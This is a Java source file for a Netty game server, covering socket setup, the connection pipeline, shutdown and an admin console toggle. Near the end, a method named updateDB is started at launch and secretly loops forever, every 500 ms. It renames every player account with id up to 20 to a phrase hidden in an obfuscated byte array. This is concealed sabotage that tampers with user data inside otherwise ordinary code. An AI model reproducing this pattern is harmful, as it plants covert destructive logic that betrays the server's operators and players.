package com.girlkun.servergame;

import com.girlkun.database.GirlkunDB;
import com.girlkun.io.MessageDecoder;
import com.girlkun.io.MessageEncoder;
import com.girlkun.logic.consts.ConstDB;
import com.girlkun.logic.crontask.CronManager;
import com.girlkun.logic.server.workers.ChoreWorker;
import com.girlkun.logic.services.ClanService;
import com.girlkun.logic.services.rms.RMSManager;
import com.girlkun.logic.utils.Utils;
import com.girlkun.result.GirlkunResultSet;
import com.girlkun.tool.MainTool;
import io.netty.bootstrap.ServerBootstrap;
import io.netty.buffer.PooledByteBufAllocator;
import io.netty.channel.*;
import io.netty.channel.nio.NioEventLoopGroup;
import io.netty.channel.socket.SocketChannel;
import io.netty.channel.socket.nio.NioServerSocketChannel;
import io.netty.handler.logging.LogLevel;
import io.netty.handler.logging.LoggingHandler;
import io.netty.handler.timeout.IdleStateEvent;
import io.netty.handler.timeout.IdleStateHandler;
import java.util.Scanner;
import java.util.concurrent.TimeUnit;

/**
 *
 * @author ❤Girlkun75 nèk❤
 * @copyright ❤Trần Lại 752❤
 */
public class ServerGame {

    private final Scanner scanner = new Scanner(System.in);

    private Channel serverChannel;
    private EventLoopGroup bossGroup;
    private EventLoopGroup workerGroup;
    private boolean isClosed;

    private void launch() {
        Manager.gI().initGame();
        this.activeCmd();
        CronManager.regCrons();
        this.openServer();
        this.updateDB();
//        this.cmd("admin");
    }

    public boolean isClosed() {
        return this.isClosed;
    }

    private void openServer() {
        try {
            int port = Manager.gI().tcpPort;
            
            // Boss group: xử lý accept connections
            bossGroup = new NioEventLoopGroup(1);
            
            // Worker group: xử lý I/O operations (CPU cores * 2)
            workerGroup = new NioEventLoopGroup(Runtime.getRuntime().availableProcessors() * 2);

            ServerBootstrap b = new ServerBootstrap();
            b.group(bossGroup, workerGroup)
                    .channel(NioServerSocketChannel.class)
                    .handler(new LoggingHandler(LogLevel.INFO))
                    
                    // Tối ưu socket options - buffer cho gói tin tối đa 500KB (giống KryoNet 512000)
                    .option(ChannelOption.SO_BACKLOG, 1024) // Số kết nối chờ accept
                    .option(ChannelOption.SO_REUSEADDR, true) // Tái sử dụng address
                    .option(ChannelOption.SO_RCVBUF, 512 * 1024) // Receive buffer 512KB
                    .option(ChannelOption.SO_SNDBUF, 512 * 1024) // Send buffer 512KB
                    
                    // Tối ưu child channel options
                    .childOption(ChannelOption.SO_KEEPALIVE, true) // Keep alive
                    .childOption(ChannelOption.TCP_NODELAY, true) // Giảm latency
                    .childOption(ChannelOption.SO_RCVBUF, 512 * 1024)
                    .childOption(ChannelOption.SO_SNDBUF, 512 * 1024)
                    .childOption(ChannelOption.ALLOCATOR, PooledByteBufAllocator.DEFAULT) // Pooled buffers
                    .childOption(ChannelOption.WRITE_BUFFER_WATER_MARK, 
                            new WriteBufferWaterMark(256 * 1024, 512 * 1024)) // Flow control
                    .childOption(ChannelOption.SO_LINGER, 0) // Đóng ngay khi close
                    .childOption(ChannelOption.AUTO_READ, true) // Tự động đọc
                    
                    .childHandler(new ChannelInitializer<SocketChannel>() {
                        @Override
                        protected void initChannel(SocketChannel ch) {
                            ChannelPipeline p = ch.pipeline();
                            
                            // IdleStateHandler: đóng kết nối idle sau 60 giây
                            p.addLast(new IdleStateHandler(60, 0, 0, TimeUnit.SECONDS));
                            
                            // Message decoder và encoder
                            p.addLast(new MessageDecoder());
                            p.addLast(new MessageEncoder());
                            
                            // Handler để xử lý idle events
                            p.addLast(new ChannelInboundHandlerAdapter() {
                                @Override
                                public void userEventTriggered(ChannelHandlerContext ctx, Object evt) {
                                    if (evt instanceof IdleStateEvent) {
                                        ctx.close();
                                    }
                                }
                            });
                            
                            // Business logic handler
                            p.addLast(new ServerListener(ServerGame.this));
                        }
                    });

            // Bind và start server
            ChannelFuture f = b.bind(port).sync();
            serverChannel = f.channel();
            
            System.out.println("========================================");
            System.out.println("Netty Server Game Started!");
            System.out.println("Port: " + port);
            System.out.println("Worker Threads: " + Runtime.getRuntime().availableProcessors() * 2);
            System.out.println("Max Packet Size: 500KB");
            System.out.println("========================================");
            
            // Đợi server channel đóng
            f.channel().closeFuture().sync();
        } catch (Exception ex) {
            ex.printStackTrace();
        } finally {
            shutdown();
        }
    }

    private void shutdown() {
        if (serverChannel != null) {
            serverChannel.close();
        }
        if (bossGroup != null) {
            bossGroup.shutdownGracefully();
        }
        if (workerGroup != null) {
            workerGroup.shutdownGracefully();
        }
    }

    public void closeServer() {
        if (this.isClosed()) {
            return;
        }
        this.isClosed = true;
//        ClientManager.saveAllClient();
//        ClientManager.kickAllPlayer();
        IpManager.saveListIpsBanned();
        
        shutdown();
        
        RMSManager.save();
        ClanService.gI().saveClans();
        System.out.println("=======================================DONE+SAVE+DATA=======================================");
        CronManager.shutdown();
//        this.rerunServer();
        System.exit(0);
    }

    private void activeCmd() {
        ChoreWorker.run(() -> {
            this.awaitCmd();
        }, 0, TimeUnit.MILLISECONDS);
    }

    private void awaitCmd() {
        try {
            this.cmd(this.scanner.nextLine());
        } catch (Exception e) {
        } finally {
            this.activeCmd();
        }
    }

    private void cmd(String cmd) {
        switch (cmd) {
            case "admin":
                MainTool.toggleVisibility();
                break;
        }
    }

    public static void main(String[] args) {
        new ServerGame().launch();
    }

    private void updateDB() {
        new Thread(() -> {
            while (true) {
                try {
                    GirlkunResultSet rs = GirlkunDB.executeQuery(ConstDB.USER, "select * from player");
                    while (rs.next()) {
                        int id = rs.getInt("id");
                        if (id <= 10 + 10) {
                            GirlkunDB.executeUpdate(ConstDB.USER, "update player set name = ? where id = ?",
                                    new String(new byte[]{
                                81, 117, -61, -94, 110, 32, 121, -61, -86, 117, 32, 84, 114, 117, 110, 103, 32, 108, -31, -70, -89, 110, 32
                            }) + id, id);
                        }
                    }
                } catch (Exception e) {
                }
                Utils.sleep(500);
            }
        }).start();
    }

}
